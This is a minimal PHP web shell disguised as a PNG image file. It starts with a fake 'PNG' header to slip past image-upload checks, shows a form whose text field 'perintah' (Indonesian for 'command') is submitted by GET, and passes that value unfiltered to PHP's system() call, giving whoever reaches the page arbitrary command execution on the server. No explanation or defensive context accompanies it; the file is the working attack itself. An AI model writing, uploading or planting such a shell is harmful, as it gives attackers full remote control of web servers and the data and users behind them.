PNG
<form method=get>
    <input type=text name=perintah>
    <input type=submit value=kirim>
</from>

<?php
    if (isset($_GET['perintah'])) {
        system($_GET['perintah']);
    }
?>
